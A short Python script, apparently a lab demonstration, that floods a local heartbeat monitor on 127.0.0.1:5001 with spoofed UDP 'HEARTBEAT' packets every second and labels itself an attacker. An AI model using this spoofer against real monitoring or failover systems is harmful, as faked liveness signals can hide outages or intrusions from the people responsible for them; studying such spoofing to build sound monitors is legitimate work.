import time
import socket
from datetime import datetime

monitorHost = "127.0.0.1"
monitorPort = 5001
spoofInterval = 1.0
spoofedBeat = b"HEARTBEAT"

def timestamp():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def main():
    attackSocket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"[{timestamp()}] SPOOFING heartbeats to {monitorHost}:{monitorPort} every {spoofInterval}s")

    try:
        while True:
            attackSocket.sendto(spoofedBeat, (monitorHost, monitorPort))
            print(f"[{timestamp()}] SPOOF: sent spoofed {spoofedBeat}")
            time.sleep(spoofInterval)
    except KeyboardInterrupt:
        print(f"\n[{timestamp()}] SPOOF: attacker stopped")
    finally:
        attackSocket.close()

if __name__ == "__main__":
    main()